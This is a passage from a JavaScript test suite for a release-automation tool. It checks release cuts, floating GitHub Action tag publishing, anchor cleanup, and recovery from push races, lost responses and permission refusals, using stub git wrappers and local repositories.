  const main = repo.at("main");
  const anchor = `${anchorPrefix}1.0.1`;
  const stale = repo.cut("direct", {
    env: {
      ...raceCutPush(repo, "refs/tags/1.0.1", anchor, main),
      GITHUB_RUN_ID: "4001",
    },
  });
  assert.equal(stale.status, 1, stale.stdout + stale.stderr);
  assert.match(stale.stderr, /stale info/);
  assert.equal(repo.at(anchor), main);
  assert.equal(repo.at("main"), main);
  assert.equal(hasRef(repo, "refs/tags/1.0.1"), false);
  assert.equal(hasRef(repo, cutRef("4001")), false);
});

test("publishes the Action unit's floating tag at the release commit and refuses a different unit commit", async (t) => {
  const repo = repository({
    githubActionUnit: "app-docs",
    targets: serviceActionTargets,
  });
  repo.change("app", "patch", "Fix the app.");
  repo.change("app-docs", "patch", "Fix the docs.");
  const cut = repo.cut("direct");
  assert.equal(cut.status, 0, cut.stderr);
  assert.equal(cut.outputs.release, "1.0.1");
  const plan = releaseStarted(cut.outputs);
  assert.deepEqual(plan.targets[actionTarget], {
    kind: actionTarget,
    release_unit: "app-docs",
    follows: [],
    consumer_path: { tag: "app-docs@0" },
  });
  assert.equal(plan.workflows[`smoked:${actionTarget}`], "smoke.yml");
  const publishWorkflow = plan.workflows[`published:${actionTarget}`];
  assert.equal(publishWorkflow, "publish-github-action-major-tag.yml");

  const directory = repo.checkout(cut.outputs.release);
  const description = repo.describeRelease(cut.outputs.release, directory);
  assert.equal(description.status, 0, description.stderr);
  const commit = description.outputs.commit;
  assert.equal(commit, repo.at("1.0.1^{commit}"));
  repo.change(null, null, "Land a later default branch commit.", {
    "README.md": "A later commit.\n",
  });
  const later = repo.at("main");
  assert.notEqual(later, commit);
  const workflowFile = join(directory, ".github/workflows", publishWorkflow);
  const script = stepScript(
    readFileSync(workflowFile, "utf8"),
    "Point the major tag at the release commit",
  );
  const publish = (env = {}) =>
    run("bash", ["-e", "-c", script], {
      cwd: directory,
      env: {
        UNITS: description.outputs.units,
        COMMIT: commit,
        RELEASE: cut.outputs.release,
        GH_TOKEN: "test-token",
        GITHUB_SERVER_URL: "https://github.example",
        ...env,
      },
    });
  const ref = "refs/tags/app-docs@0";
  const create = publish();
  assert.equal(create.status, 0, create.stderr);
  assert.match(create.stderr, /\[new tag\]/);
  assert.equal(repo.at(ref), commit);

  // A tag on the right commit already counts, including an annotated tag.
  ok(
    "git",
    [
      "tag",
      "--annotate",
      "--force",
      "app-docs@0",
      "-m",
      "Existing tag",
      commit,
    ],
    { cwd: repo.origin },
  );
  const annotation = repo.at(ref);
  const retry = publish();
  assert.equal(retry.status, 0, retry.stderr);
  assert.match(retry.stdout, /already points to/);
  assert.equal(repo.at(ref), annotation);

  ok("git", ["update-ref", ref, later], { cwd: repo.origin });
  ok("git", ["tag", "--force", "app-docs@0.1.1", "HEAD^"], { cwd: directory });
  const mismatch = publish();
  assert.equal(mismatch.status, 1, mismatch.stderr);
  assert.match(
    mismatch.stdout,
    /Action unit tag app-docs@0\.1\.1 does not point to the release commit/,
  );
  assert.equal(repo.at(ref), later);

  ok(
    "git",
    ["fetch", "origin", "+refs/tags/app-docs@0.1.1:refs/tags/app-docs@0.1.1"],
    { cwd: directory },
  );
  const move = publish();
  assert.equal(move.status, 0, move.stderr);
  assert.match(move.stderr, /\(forced update\)/);
  assert.equal(repo.at(ref), commit);

  const git = ok("bash", ["-c", "command -v git"]);
  const bin = mkdtempSync(join(scratch, "tag-publisher-"));
  writeFileSync(
    join(bin, "git"),
    `#!/usr/bin/env bash
set -euo pipefail
case "$1" in
  ls-remote|push)
    test "$GIT_CONFIG_COUNT" = 1
    test "$GIT_CONFIG_KEY_0" = "http.https://github.example/.extraheader"
    test "$GIT_CONFIG_VALUE_0" = "AUTHORIZATION: basic $(printf x-access-token:test-token | base64 -w0)"
    ;;
esac
if [[ "$1" == ls-remote && "$3" == 'refs/heads/intentional-release/anchor/*' && -n "\${RACED_ANCHOR:-}" ]]; then
  "$REAL_GIT" "$@"
  "$REAL_GIT" -C "$ORIGIN" update-ref "$ANCHOR" "$RACED_ANCHOR"
elif [[ "$1" == ls-remote && -n "\${RACED_COMMIT:-}" ]]; then
  "$REAL_GIT" "$@"
  "$REAL_GIT" -C "$ORIGIN" update-ref "$REF" "$RACED_COMMIT"
elif [[ "$1" == push && "\${REFUSE_WORKFLOWS:-}" == true ]]; then
  echo 'refusing to allow a GitHub App to create or update workflow .github/workflows/version.yml without workflows permission' >&2
  exit 1
else
  exec "$REAL_GIT" "$@"
fi
`,
    { mode: 0o755 },
  );
  const useWrapper = {
    PATH: `${bin}:${process.env.PATH}`,
    REAL_GIT: git,
    ORIGIN: repo.origin,
    REF: ref,
  };

  await t.test("the push lease preserves a concurrent tag move", () => {
    const raced = repo.at("1.0.1^");
    ok("git", ["update-ref", ref, later], { cwd: repo.origin });
    const rejected = publish({ ...useWrapper, RACED_COMMIT: raced });
    assert.equal(rejected.status, 1, rejected.stdout + rejected.stderr);
    assert.match(rejected.stderr, /stale info/);
    assert.equal(repo.at(ref), raced);
  });

  await t.test(
    "only the tag step receives the credential and workflow permission refusals explain how to investigate",
    () => {
      const job = JSON.parse(
        ok("yq", ["-o=json", ".jobs.publish", workflowFile]),
      );
      assert.equal(job.steps[0].with["persist-credentials"], false);
      assert.deepEqual(
        job.steps.flatMap((step) => step.env?.GH_TOKEN ?? []),
        [`\${{ github.token }}`],
      );
      ok("git", ["update-ref", ref, later], { cwd: repo.origin });
      const rejected = publish({ ...useWrapper, REFUSE_WORKFLOWS: "true" });
      assert.equal(rejected.status, 1);
      assert.match(rejected.stderr, /refusing to allow a GitHub App/);
      assert.match(
        rejected.stdout,
        /workflow files differ from every branch tip and GITHUB_TOKEN cannot carry the workflows permission/,
      );
      assert.equal(repo.at(ref), later);
    },
  );

  await t.test(
    "an anchor moved after the read keeps its branch and produces a warning",
    () => {
      const anchor = `${anchorPrefix}${cut.outputs.release}`;
      ok("git", ["update-ref", anchor, commit], { cwd: repo.origin });
      const summary = join(repo.root, "anchor-cleanup.md");
      const published = publish({
        ...useWrapper,
        ANCHOR: anchor,
        RACED_ANCHOR: later,
        GITHUB_STEP_SUMMARY: summary,
      });
      assert.equal(published.status, 0, published.stderr);
      assert.equal(repo.at(ref), commit);
      assert.equal(repo.at(anchor), later);
      assert.match(
        readFileSync(summary, "utf8"),
        /Could not delete intentional-release\/anchor\/1\.0\.1/,
      );
    },
  );

  await t.test(
    "the publisher attempts its own anchor even if older-anchor evaluation fails",
    () => {
      const anchor = `${anchorPrefix}${cut.outputs.release}`;
      ok("git", ["update-ref", anchor, commit], { cwd: repo.origin });
      writeFileSync(
        join(bin, "node"),
        "#!/usr/bin/env bash\necho 'selector failed' >&2\nexit 1\n",
        { mode: 0o755 },
      );
      const published = publish(useWrapper);
      assert.equal(published.status, 0, published.stdout + published.stderr);
      assert.equal(hasRef(repo, anchor), false);
      assert.match(published.stderr, /selector failed/);
      assert.match(
        published.stdout,
        /::warning::Could not evaluate older release anchors/,
      );
    },
  );
});

const olderAnchors = (cwd, version, lines) =>
  ok(
    "node",
    [
      ".github/actions/intentional-release/publish/older-anchors.mjs",
      "app-docs",
      version,
      anchorPrefix,
      `${anchorPrefix}current`,
    ],
    { cwd, input: lines.join("\n") },
  );

test("selects a verified older anchor by the Action unit even when a different unit names the release", () => {
  const repo = repository({
    targets: serviceActionTargets,
    githubActionUnit: "app-docs",
  });
  repo.change("app", "patch", "Fix the app with the docs.");
  repo.change("app-docs", "patch", "Fix the docs.");
  const together = repo.cut("direct");
  assert.equal(together.status, 0, together.stderr);
  assert.equal(together.outputs.release, "1.0.1");
  const both = `${repo.at("main")}\t${anchorPrefix}1.0.1`;
  assert.equal(repo.at(`${anchorPrefix}1.0.1`), repo.at("main"));

  repo.change("app", "patch", "Fix only the app.");
  const app = repo.cut("direct");
  assert.equal(app.status, 0, app.stderr);
  assert.equal(app.outputs.release, "1.0.2");
  const wrongUnit = `${repo.at("main")}\t${anchorPrefix}1.0.2`;
  const wrongCommit = `${repo.at("main")}\t${anchorPrefix}1.0.1`;
  const missing = `${repo.at("main")}\t${anchorPrefix}invalid`;
  const directory = repo.checkout();
  ok(
    "git",
    [
      "tag",
      "-a",
      "invalid",
      "-m",
      "intentional release record\n\ntag-id: release-unit/app-docs/primary\nversion: 0.1.fake",
    ],
    { cwd: directory },
  );
  assert.equal(
    olderAnchors(directory, "0.1.2", [both, wrongUnit, wrongCommit, missing]),
    both,
  );
  assert.equal(olderAnchors(directory, "0.1.1+current", [both]), "");
  assert.equal(olderAnchors(directory, "9.0.0", [both, wrongUnit]), both);

  const bin = mkdtempSync(join(repo.root, "bad-verification-"));
  writeFileSync(
    join(bin, "intentional"),
    `#!/usr/bin/env bash
if [[ "$*" == *" bad-json" ]]; then echo '{'; exit 0; fi
exec "$REAL_INTENTIONAL" "$@"
`,
    { mode: 0o755 },
  );
  const malformed = `${repo.at("main")}\t${anchorPrefix}bad-json`;
  const swept = run(
    "node",
    [
      ".github/actions/intentional-release/publish/older-anchors.mjs",
      "app-docs",
      "9.0.0",
      anchorPrefix,
      `${anchorPrefix}current`,
    ],
    {
      cwd: directory,
      input: [missing, malformed, both, wrongUnit].join("\n"),
      env: {
        PATH: `${bin}:${process.env.PATH}`,
        REAL_INTENTIONAL: ok("bash", ["-c", "command -v intentional"]),
      },
    },
  );
  assert.equal(swept.status, 0, swept.stdout + swept.stderr);
  assert.equal(swept.stdout.trim(), both);
  assert.match(
    swept.stderr,
    /::notice::Kept anchor intentional-release\/anchor\/invalid\. intentional verify refused invalid: tag-record-invalid/,
  );
  assert.match(
    swept.stderr,
    /::notice::Kept anchor intentional-release\/anchor\/bad-json\. intentional verify returned invalid JSON/,
  );
});

test("omits the floating tag, its steps, and the unused publish gate from a prerelease", () => {
  const repo = repository({
    targets: serviceActionTargets,
    hooks: [`page publish-docs.yml app follows=${actionTarget}`],
    workflows: { "publish-docs.yml": callable },
  });
  repo.change("app", "minor", "Add a beta feature.");
  const bin = mkdtempSync(join(scratch, "channel-"));
  const intentional = ok("bash", ["-c", "command -v intentional"]);
  // The version workflow cuts stable releases. Exercise the same cut with
  // Intentional's actual channel option, without adding a workflow input.
  writeFileSync(
    join(bin, "intentional"),
    `#!/usr/bin/env bash
case "$1" in
  plan|apply|--directory) exec "$INTENTIONAL_BIN" "$@" --channel beta ;;
  *) exec "$INTENTIONAL_BIN" "$@" ;;
esac
`,
    { mode: 0o755 },
  );
  const cut = repo.cut("direct", {
    env: { PATH: `${bin}:${process.env.PATH}`, INTENTIONAL_BIN: intentional },
  });
  assert.equal(cut.status, 0, cut.stdout + cut.stderr);
  assert.match(cut.outputs.release, /^1\.1\.0-beta\./);
  const plan = releaseStarted(cut.outputs);
  assert.deepEqual(plan.targets, {});
  assert.equal(plan.gates.includes("publish-verification"), false);
  assert.deepEqual(Object.keys(plan.workflows), [
    "built",
    "ran:page",
    "announced",
  ]);
  assert.deepEqual(plan.hooks, { page: { release_unit: "app", follows: [] } });
  const description = repo.describeRelease(cut.outputs.release);
  assert.equal(description.status, 0, description.stderr);
  assert.deepEqual(JSON.parse(description.outputs.targets), []);
  assert.equal(
    run(
      "git",
      [
        "show-ref",
        "--verify",
        "--quiet",
        `${anchorPrefix}${cut.outputs.release}`,
      ],
      { cwd: repo.origin },
    ).status,
    1,
  );
});

test("a conflicting anchor leaves both the release tags and the default branch untouched", () => {
  const repo = repository({ targets: serviceActionTargets });
  repo.change("app", "patch", "Fix the app.");
  const main = repo.at("main");
  const conflict = `${anchorPrefix}1.0.1`;
  ok("git", ["update-ref", conflict, main], { cwd: repo.origin });
  const refused = repo.cut("direct");
  assert.equal(refused.status, 1);
  assert.match(
    refused.stdout,
    /intentional-release\/anchor\/1\.0\.1 already points/,
  );
  assert.deepEqual(refused.outputs, {});
  assert.equal(repo.at("main"), main);
  assert.equal(repo.at(conflict), main);
  assert.deepEqual(repo.tagsAt(main), []);
});

test("a Proven cut writes no workflow-token anchor or candidate marker", () => {
  for (const route of ["direct", "pull-request"]) {
    const repo = repository({
      targets: serviceActionTargets,
      requiresPullRequests: route === "pull-request",
    });
    const path = ".github/intentional/plan.json";
    const plan = JSON.parse(readFileSync(join(repo.seed, path), "utf8"));
    plan.level = "proven";
    repo.change("app", "patch", "Fix the app.", {
      [path]: JSON.stringify(plan),
    });
    const cut = repo.cut(route);
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(hasRef(repo, markerRef), false);
    if (route === "pull-request") {
      assert.equal(cut.outputs["pull-request"], "true");
      landCandidate(repo);
      const landed = repo.cut(route);
      assert.equal(landed.status, 0, landed.stdout + landed.stderr);
      assert.equal(landed.outputs.release, "1.0.1");
    } else {
      assert.equal(cut.outputs.release, "1.0.1");
    }
    assert.equal(hasRef(repo, `${anchorPrefix}1.0.1`), false);
    assert.equal(hasRef(repo, markerRef), false);
  }
});

test("a GitHub workflow permission refusal identifies the after-apply edit on both cut routes", () => {
  for (const route of ["direct", "pull-request"]) {
    const repo = repository({ targets: serviceActionTargets });
    repo.change("app", "patch", "Fix the app.");
    const main = repo.at("main");
    writeFileSync(
      join(repo.origin, "hooks/pre-receive"),
      "#!/usr/bin/env bash\necho 'refusing to allow a GitHub App to create or update workflow .github/workflows/changed.yml without workflows permission' >&2\nexit 1\n",
      { mode: 0o755 },
    );
    const afterApply = "echo 'name: Changed' > .github/workflows/changed.yml";
    const summary = join(repo.root, "refusal.md");
    const refused = repo.cut(route, {
      env: { AFTER_APPLY: afterApply, GITHUB_STEP_SUMMARY: summary },
    });
    assert.equal(refused.status, 1, refused.stdout + refused.stderr);
    assert.match(refused.stderr, /without workflows permission/);
    const explanation = readFileSync(summary, "utf8");
    assert.ok(explanation.includes(afterApply));
    assert.match(
      explanation,
      /version commit must keep the default branch's workflow files/,
    );
    assert.deepEqual(refused.outputs, {});
    assert.equal(repo.at("main"), main);
    assert.deepEqual(repo.tagsAt(main), []);
  }
});

const workflowRefusal =
  "refusing to allow a GitHub App to create or update workflow .github/workflows/changed.yml without workflows permission";

const rejectCutPush = (repo, message) => {
  writeFileSync(
    join(repo.origin, "hooks/pre-receive"),
    `#!/usr/bin/env bash
echo '${message}' >&2
exit 1
`,
    { mode: 0o755 },
  );
};

const loseAtomicPushResponse = (repo) => {
  const bin = mkdtempSync(join(repo.root, "lost-push-response-"));
  writeFileSync(
    join(bin, "git"),
    `#!/usr/bin/env bash
set -euo pipefail
if [[ "$1" == push && "$2" == --atomic ]]; then
  "$REAL_GIT" "$@"
  echo 'Connection lost after pushing the refs.' >&2
  exit 1
fi
exec "$REAL_GIT" "$@"
`,
    { mode: 0o755 },
  );
  return {
    PATH: `${bin}:${process.env.PATH}`,
    REAL_GIT: ok("bash", ["-c", "command -v git"]),
  };
};

test("tag cut ruleset diagnostics name the ref reported by GitHub", () => {
  for (const ref of [
    "refs/heads/main",
    "refs/tags/1.0.1",
    `${anchorPrefix}1.0.1`,
  ]) {
    const repo = repository({ targets: serviceActionTargets });
    repo.change("app", "patch", "Fix the app.");
    rejectCutPush(
      repo,
      `error: GH013: Repository rule violations found for ${ref}.`,
    );
    const refused = repo.cut("direct");
    assert.equal(refused.status, 1, refused.stdout + refused.stderr);
    assert.ok(
      refused.stdout.includes(`GitHub rules refused ${ref}.`),
      refused.stdout,
    );
    assert.equal(
      refused.stdout.includes("branches matching intentional-release/**/*"),
      ref.startsWith(anchorPrefix),
    );
  }
});

test("a landed workflow permission refusal gives recovery for the selected cut route", () => {
  for (const route of ["direct", "pull-request"]) {
    const repo = repository({
      targets: serviceActionTargets,
      requiresPullRequests: true,
    });
    repo.change("app", "patch", "Fix the app.");
    assert.equal(repo.cut("pull-request").status, 0);
    const landed = landCandidate(repo);
    rejectCutPush(repo, workflowRefusal);
    const refused = repo.cut(route);
    assert.equal(refused.status, 1, refused.stdout + refused.stderr);
    assert.ok(
      refused.stdout.includes(`Could not tag landed commit ${landed}`),
      refused.stdout,
    );
    if (route === "direct") {
      assert.match(
        refused.stdout,
        /Restore a branch tip with that commit's workflow files/,
      );
      assert.doesNotMatch(
        refused.stdout,
        /candidate|merge the rebuilt pull request/,
      );
    } else {
      const marker = repo.at(markerRef);
      assert.ok(
        refused.stdout.includes(`intentional-release/candidate was ${marker}`),
      );
      assert.match(refused.stdout, /merge the rebuilt pull request/);
    }
    assert.deepEqual(refused.outputs, {});
  }
});

test("a candidate workflow permission refusal without an after-apply change points to the newer cut", () => {
  const repo = repository({ requiresPullRequests: true });
  repo.change("app", "patch", "Fix the app.");
  rejectCutPush(repo, workflowRefusal);
  const refused = repo.cut("pull-request");
  assert.equal(refused.status, 1, refused.stdout + refused.stderr);
  assert.match(
    refused.stdout,
    /The default branch's .github\/workflows\/ files changed during the cut/,
  );
  assert.match(
    refused.stdout,
    /newer commit rebuilds intentional-release\/next and moves intentional-release\/candidate/,
  );
});

test("Release contents compares workflow trees and chooses recovery from the default branch's intents", () => {
  const repo = repository({ requiresPullRequests: true });
  repo.change("app", "patch", "Fix the app.");
  const prepared = repo.cut("pull-request");
  assert.equal(prepared.status, 0, prepared.stderr);
  const next = repo.at("refs/heads/intentional-release/next");
  const checkDirectory = (cwd) =>
    run(
      "bash",
      [".github/actions/intentional-release/cut/release-contents.sh", "main"],
      {
        cwd,
        env: { RUNNER_TEMP: repo.root },
      },
    );
  const check = (checkout = "origin/intentional-release/next") =>
    checkDirectory(repo.checkout(checkout));
  assert.equal(check().status, 0);
  ok("git", ["update-ref", "-d", markerRef], { cwd: repo.origin });
  const missing = check();
  assert.equal(missing.status, 1, missing.stderr);
  assert.match(
    missing.stdout,
    /Pending intents in the merge preview: none\. Pending intents on main: .+\. Branch intentional-release\/candidate is missing/,
  );
  assert.match(
    missing.stdout,
    /rebuilds intentional-release\/next.*re-run Release contents/,
  );
  // The default tip now includes the release's changes and has no intent.
  // Model an Update branch preview carrying a workflow change.
  ok("git", ["update-ref", "refs/heads/main", next], { cwd: repo.origin });
  ok("git", ["update-ref", markerRef, next], { cwd: repo.origin });
  repo.change(null, null, "Change a file outside workflows.", {
    "README.md": "A different readme.\n",
  });
  assert.notEqual(repo.at("main^{tree}"), repo.at(`${markerRef}^{tree}`));
  const sameWorkflows = check("main");
  assert.equal(
    sameWorkflows.status,
    0,
    sameWorkflows.stdout + sameWorkflows.stderr,
  );
  repo.change(null, null, "Change a workflow after the cut.", {
    ".github/workflows/probe.yml": "name: Changed workflow\n",
  });
  const different = check("main");
  assert.equal(different.status, 1, different.stderr);
  assert.match(
    different.stdout,
    /Pending intents in the merge preview: none\. Pending intents on main: none/,
  );
  assert.match(
    different.stdout,
    /tree differs from intentional-release\/candidate/,
  );
  assert.match(
    different.stdout,
    /at the release pull request's head and re-run Release contents/,
  );
  ok("git", ["update-ref", markerRef, repo.at("main")], { cwd: repo.origin });
  assert.equal(check("main").status, 0);
  const preview = repo.checkout("main");
  ok(
    "intentional",
    [
      "add",
      "--release-unit",
      "app:patch",
      "--message",
      "An intent in the preview only.",
    ],
    { cwd: preview },
  );
  const pendingInPreview = checkDirectory(preview);
  assert.equal(pendingInPreview.status, 1, pendingInPreview.stderr);
  assert.match(
    pendingInPreview.stdout,
    /Pending intents in the merge preview: .+\. Pending intents on main: none/,
  );
  assert.match(
    pendingInPreview.stdout,
    /Update the release pull request to include the pending intents listed for the merge preview/,
  );
});

test("standalone Release contents requires the candidate's workflow tree", () => {
  const repo = repository({
    targets: ["github-release"],
    requiresPullRequests: true,
    releaseContentsCheck: true,
  });
  repo.change("app", "patch", "Fix the app.");
  const candidate = repo.checkout();
  ok("intentional", ["apply"], { cwd: candidate });
  ok("git", ["add", "--all"], { cwd: candidate });
  ok("git", ["commit", "--quiet", "--message", "Prepare the release"], {
    cwd: candidate,
  });
  ok("git", ["push", "origin", `HEAD:${nextRef}`, `HEAD:${markerRef}`], {
    cwd: candidate,
  });
  const plan = JSON.parse(
    readFileSync(join(candidate, ".github/intentional/plan.json"), "utf8"),
  );
  assert.ok(!Object.hasOwn(plan, "level"));
  const checkStep = readYaml(
    join(candidate, ".github/workflows/release-contents.yml"),
    '.jobs.release-contents.steps[] | select(.name == "Check the merge preview and candidate marker")',
  );
  const check = () => {
    const preview = repo.checkout("origin/intentional-release/next");
    ok("git", ["merge", "--quiet", "--no-edit", "--no-ff", "origin/main"], {
      cwd: preview,
    });
    return run("bash", ["-c", checkStep.run], {
      cwd: preview,
      env: { DEFAULT_BRANCH: "main", RUNNER_TEMP: repo.root },
    });
  };
  repo.change(null, null, "Change a file outside workflows.", {
    "README.md": "A different readme.\n",
  });
  const matching = check();
  assert.equal(matching.status, 0, matching.stdout + matching.stderr);

  repo.change(null, null, "Change a workflow after the cut.", {
    ".github/workflows/probe.yml": "name: Changed workflow\n",
  });
  const different = check();
  assert.equal(different.status, 1, different.stdout + different.stderr);
  assert.match(
    different.stdout,
    /tree differs from intentional-release\/candidate/,
  );

  ok("git", ["update-ref", "-d", markerRef], { cwd: repo.origin });
  const missing = check();
  assert.equal(missing.status, 1, missing.stdout + missing.stderr);
  assert.match(
    missing.stdout,
    /Branch intentional-release\/candidate is missing/,
  );
});

describe("the cut on the default branch route", () => {
  test("lands the version commit and its tag together, and reports the release plan", () => {
    const repo = repository();
    repo.change("app", "minor", "Add a feature.");
    const cut = repo.cut("direct");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(repo.subject("main"), "chore(release): app 1.1.0");
    assert.deepEqual(repo.tagsAt("main"), ["1.1.0"]);
    assert.equal(cut.outputs.release, "1.1.0");
    assert.deepEqual(JSON.parse(cut.outputs.units), [
      { id: "app", version: "1.1.0", tag: "1.1.0" },
    ]);
    const plan = releaseStarted(cut.outputs);
    assert.deepEqual(Object.keys(plan.targets), ["github-release", "npm"]);
    assert.deepEqual(plan.targets.npm.follows, ["github-release"]);
    assert.deepEqual(plan.units, [
      { id: "app", version: "1.1.0", tag: "1.1.0" },
    ]);
    const verified = JSON.parse(
      run("intentional", ["verify", "1.1.0", "--json"], {
        cwd: repo.checkout(),
      }).stdout,
    );
    assert.equal(verified.verified, true, JSON.stringify(verified));
    // The next cut finds nothing to release.
    const again = repo.cut("direct");
    assert.equal(again.status, 0, again.stderr);
    assert.deepEqual(again.outputs, {});
    assert.match(again.stdout, /the last release, app 1\.1\.0, is tagged/);
  });

  test("opens a release on rerun after its direct atomic push lost the response", async () => {
    const repo = repository({ targets: serviceActionTargets });
    repo.change("app", "patch", "Fix the app.");
    repo.change("app-docs", "minor", "Document the fix.");
    const ciCommit = repo.at("main");
    const first = repo.cut("direct", {
      env: { ...loseAtomicPushResponse(repo), GITHUB_RUN_ID: "4001" },
    });
    assert.equal(first.status, 1, first.stdout + first.stderr);
    assert.match(first.stderr, /Connection lost after pushing the refs/);
    assert.deepEqual(first.outputs, {});
    const landed = repo.at("main");
    assert.equal(repo.at("main^1"), ciCommit);
    assert.deepEqual(repo.tagsAt("main"), ["1.0.1", "app-docs@0.1.1"]);
    assert.equal(repo.at(`${anchorPrefix}1.0.1`), landed);
    const record = cutRef("4001");
    assert.equal(
      ok("git", ["show", "--no-patch", "--format=%b", record], {
        cwd: repo.origin,
      }),
      landed,
    );
    assert.equal(ok("git", ["ls-tree", record], { cwd: repo.origin }), "");

    repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
    const tip = repo.at("main");
    const again = repo.cut("direct", {
      directory: repo.checkout(ciCommit),
      env: {
        GITHUB_RUN_ID: "4001",
        GITHUB_RUN_ATTEMPT: "2",
        AFTER_APPLY: "exit 99",
      },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.equal(again.outputs.release, "1.0.1");
    const plan = releaseStarted(again.outputs);
    assert.deepEqual(
      plan.units.map(({ tag }) => tag),
      ["1.0.1", "app-docs@0.1.1"],
    );
    assert.equal(plan.targets[actionTarget].kind, actionTarget);
    assert.equal(repo.at("main"), tip);
    assert.equal(repo.at(`${anchorPrefix}1.0.1`), landed);

    const service = new World({ tag: again.outputs.release });
    const event = service.fromWorkflow(
      "ReleaseStarted",
      4001,
      2,
      "version.yml",
      {
        body: { plan },
      },
    );
    assert.deepEqual(await service.send(event), { outcome: "applied" });
    await service.deliver();
    assert.equal((await service.state()).state, "open");
    assert.deepEqual(service.github.stepsDispatched(), ["built"]);
    assert.deepEqual(service.index.checkRuns, [9001]);

    assert.equal(again.outputs["cut-record"], repo.at(record));
    const cleanup = deleteReportedCut(repo, "4001", again);
    assert.equal(cleanup.status, 0, cleanup.stdout + cleanup.stderr);
    assert.equal(hasRef(repo, record), false);
  });

  test("a normal cut deletes its record after a successful report", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    const head = repo.at("main");
    const cut = repo.cut("direct", { env: { GITHUB_RUN_ID: "4001" } });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(cut.outputs.release, "1.0.1");
    const record = cutRef("4001");
    assert.equal(repo.at(record), cut.outputs["cut-record"]);

    const cleanup = deleteReportedCut(repo, "4001", cut);
    assert.equal(cleanup.status, 0, cleanup.stdout + cleanup.stderr);
    assert.equal(hasRef(repo, record), false);

    const again = repo.cut("direct", {
      directory: repo.checkout(head),
      env: { GITHUB_RUN_ID: "4001", GITHUB_RUN_ATTEMPT: "2" },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, {});
  });

  test("report cleanup keeps a record that changed since the cut", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    const cut = repo.cut("direct", { env: { GITHUB_RUN_ID: "4001" } });
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    const record = cutRef("4001");
    const changed = repo.at("main");
    const cleanup = deleteReportedCut(
      repo,
      "4001",
      cut,
      raceCutPush(repo, `:${record}`, record, changed),
    );
    assert.equal(cleanup.status, 0, cleanup.stdout + cleanup.stderr);
    assert.equal(repo.at(record), changed);
    assert.match(
      cleanup.stdout,
      /::warning::Could not delete intentional-release\/cut\/4001/,
    );
  });

  test("a pre-existing record for another release cannot be recovered", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    const previous = repo.cut("direct", { env: { GITHUB_RUN_ID: "4001" } });
    assert.equal(previous.status, 0, previous.stdout + previous.stderr);
    assert.equal(previous.outputs.release, "1.0.1");
    const record = cutRef("4002");
    ok("git", ["update-ref", record, cutRef("4001")], { cwd: repo.origin });

    repo.change("app", "patch", "Fix the app again.");
    const head = repo.at("main");
    const first = repo.cut("direct", { env: { GITHUB_RUN_ID: "4002" } });
    assert.equal(first.status, 1, first.stdout + first.stderr);
    assert.match(first.stderr, /stale info/);
    assert.deepEqual(first.outputs, {});
    assert.equal(repo.at("main"), head);
    assert.equal(hasRef(repo, "refs/tags/1.0.2"), false);

    const again = repo.cut("direct", {
      directory: repo.checkout(head),
      env: { GITHUB_RUN_ID: "4002", GITHUB_RUN_ATTEMPT: "2" },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, {});
    assert.match(again.stdout, /::warning::The recorded cut .* does not match/);
    assert.equal(repo.at("main"), head);
    assert.equal(hasRef(repo, "refs/tags/1.0.2"), false);
  });

  test("a rerun declines when its recorded commit left the default branch", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    const head = repo.at("main");
    const first = repo.cut("direct", {
      env: { ...loseAtomicPushResponse(repo), GITHUB_RUN_ID: "4001" },
    });
    assert.equal(first.status, 1, first.stdout + first.stderr);
    assert.match(first.stderr, /Connection lost after pushing the refs/);
    assert.equal(repo.at("main^1"), head);
    const landed = repo.at("1.0.1^{commit}");
    ok("git", ["update-ref", "refs/heads/main", head, landed], {
      cwd: repo.origin,
    });

    const again = repo.cut("direct", {
      directory: repo.checkout(head),
      env: { GITHUB_RUN_ID: "4001", GITHUB_RUN_ATTEMPT: "2" },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, {});
    assert.match(
      again.stdout,
      /::warning::The recorded cut .* is no longer on main/,
    );
    assert.equal(repo.at("main"), head);
    assert.equal(repo.at("1.0.1^{commit}"), landed);
    assert.equal(hasRef(repo, cutRef("4001")), true);
  });

  test("a rerun that found a release already tagged reports nothing", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    const released = repo.cut("direct", { env: { GITHUB_RUN_ID: "4001" } });
    assert.equal(released.outputs.release, "1.0.1");

    repo.change(null, null, "docs: say more", { "README.md": "More.\n" });
    const ciCommit = repo.at("main");
    const first = repo.cut("direct", { env: { GITHUB_RUN_ID: "4002" } });
    assert.equal(first.status, 0, first.stdout + first.stderr);
    assert.deepEqual(first.outputs, {});
    assert.match(first.stdout, /the last release, app 1\.0\.1, is tagged/);

    const again = repo.cut("direct", {
      directory: repo.checkout(ciCommit),
      env: { GITHUB_RUN_ID: "4002", GITHUB_RUN_ATTEMPT: "2" },
    });
    assert.equal(again.status, 0, again.stdout + again.stderr);
    assert.deepEqual(again.outputs, {});
    assert.match(again.stdout, /Run 4002 has no recorded cut/);
    assert.equal(hasRef(repo, cutRef("4002")), false);
  });

  test("a rerun requires every planned tag on origin to point to the landed commit", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    repo.change("app-docs", "minor", "Document the fix.");
    const ciCommit = repo.at("main");
    const first = repo.cut("direct", {
      env: { ...loseAtomicPushResponse(repo), GITHUB_RUN_ID: "4001" },
    });
    assert.equal(first.status, 1, first.stdout + first.stderr);
    const landed = repo.at("main");
    const checkout = repo.checkout(ciCommit);
    ok("git", ["tag", "-fa", "app-docs@0.1.1", "-m", "Moved tag", ciCommit], {
      cwd: repo.origin,
    });
    assert.equal(repo.at("app-docs@0.1.1^{commit}"), ciCommit);

    const again = repo.cut("direct", {
      directory: checkout,
